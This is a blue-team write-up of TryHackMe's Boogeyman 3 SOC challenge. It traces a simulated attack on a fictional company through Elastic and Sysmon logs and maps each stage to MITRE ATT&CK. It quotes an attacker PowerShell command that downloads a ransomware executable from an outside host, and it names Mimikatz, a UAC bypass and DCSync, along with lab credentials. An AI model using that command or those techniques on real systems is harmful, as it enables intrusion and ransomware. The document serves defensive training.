# Boogeyman 3 - SOC Analyst Investigation Write-up

**Platform:** TryHackMe  
**Path:** SOC Level 1 Learning Path  
**Difficulty:** Medium  
**Tools Used:** Elastic Stack (Kibana), Sysmon, Windows Event Logs

---

## Challenge Overview

Boogeyman 3 is a comprehensive blue team challenge focused on analyzing a multi-stage cyber attack against a fictional company (Quick Logistics LLC). The scenario involves investigating an advanced persistent threat (APT) that gains initial access, establishes persistence, escalates privileges, dumps credentials, moves laterally, and ultimately deploys ransomware.

**Key Skills Demonstrated:**
- Windows event log analysis
- Sysmon log correlation
- Lateral movement detection
- Credential dumping identification
- C2 (Command & Control) traffic analysis

---

## Investigation Timeline

### Phase 1: Initial Access & Persistence
**Objective:** Identify initial compromise and persistence mechanisms

**Key Findings:**
- **Malicious PID:** 6392 (initial implant process)
- **Persistence Method:** Scheduled task named "Review" created via schtasks.exe
- **UAC Bypass:** fodhelper.exe abuse for privilege escalation

**KQL Queries Used:**
```kql

# process.pid:6392
winlog.event_data.TaskName:*Review*
process.executable:*fodhelper.exe*

Phase 2: Credential Access
Objective: Identify credential dumping activity

Key Findings:

Tool Used: Mimikatz (lsadump::sam)
Initial Credentials Compromised: itadmin:F84769D250EB95EB2D7D8B4A1C5613F2
Method: Pass-the-Hash attack preparation
Detection Logic:
Filtered Sysmon Event ID 1 (Process Create) for mimikatz.exe execution and monitored command-line arguments for sekurlsa::logonpasswords.

Phase 3: C2 Communication
Objective: Identify Command & Control infrastructure

Key Finding:

C2 Server: 165.232.170.151:80
Analysis:
Network connection events (Sysmon Event ID 3) revealed outbound HTTP connections to the attacker's infrastructure. The C2 operated over port 80 to blend with normal web traffic.

Phase 4: Lateral Movement
Objective: Track attacker movement across the network

Key Findings:

Source Host: Initial compromised workstation
Target Host: WKSTN-1327
Credentials Used: QUICKLOGISTICS\allan.smith:Tr!ckyP@ssw0rd987
Method: PowerShell Invoke-Command via WinRM
Parent Process: wsmprovhost.exe (WinRM service process)
Discovery Method:
Analyzed PowerShell operational logs and Sysmon process creation events for Invoke-Command patterns. The IT_Automation.ps1 file discovered on a network share contained the cleartext credentials used for lateral movement.

Phase 5: Domain Compromise
Objective: Identify Domain Controller access and DCSync attack

Key Findings:

Target: Domain Controller (DC01)
Attack Type: DCSync (Directory Replication Service)
Accounts Dumped:
Administrator
backupda (backup domain admin)
Detection:
Monitored for Event ID 4662 (Operation was performed on an object) with specific access masks associated with DCSync replication requests.

Phase 6: Ransomware Deployment
Objective: Identify ransomware payload and delivery mechanism

Key Finding:

Download URL: http://ff.sillytechninja.io/ransomboogey.exe
Method: PowerShell Invoke-WebRequest (iwr)
Payload: ransomboogey.exe
Command Observed:

powershell
powershell.exe -c "iwr http://ff.sillytechninja.io/ransomboogey.exe -outfile ransomboogey.exe"
Attack Chain Summary
Stage	Technique	MITRE ATT&CK ID
Initial Access	Unknown (likely phishing)	T1566
Execution	PowerShell, rundll32	T1059.001, T1218.011
Persistence	Scheduled Task	T1053.005
Privilege Escalation	UAC Bypass (fodhelper)	T1548.002
Credential Access	Mimikatz (LSASS dump)	T1003.001
Credential Access	DCSync	T1003.006
Lateral Movement	Pass-the-Hash, WinRM	T1550.002, T1021.006
Command & Control	HTTP C2 Channel	T1071.001
Impact	Ransomware Deployment	T1486
Key Lessons Learned
Correlation is Critical: Individual events (process creation, network connections, file access) tell only part of the story. Correlating across multiple log sources revealed the full attack chain.

Living Off the Land: The attacker heavily abused legitimate Windows tools (PowerShell, schtasks, fodhelper, WinRM) making signature-based detection challenging.

Credential Hygiene: Cleartext credentials in PowerShell scripts (IT_Automation.ps1) enabled lateral movement. This highlights the importance of secure credential storage.

DCSync Detection: Monitoring for replication requests from non-domain controller accounts is crucial for detecting domain-wide credential compromise.

Tools & Resources
Elastic Stack (Elasticsearch, Kibana) for log aggregation and analysis
Sysmon for endpoint telemetry
KQL (Kibana Query Language) for log searching
MITRE ATT&CK Framework for technique classification
Conclusion
The Boogeyman 3 challenge demonstrated a realistic APT-style attack chain from initial access through ransomware deployment. Through careful log analysis and correlation, each stage of the attack was identified and mapped to the MITRE ATT&CK framework. This investigation reinforced the importance of comprehensive logging (process, network, PowerShell, authentication) for effective threat detection and response.

Status: ✅ Completed
Date Completed: September 2026
Training Path: SOC Level 1 (TryHackMe)
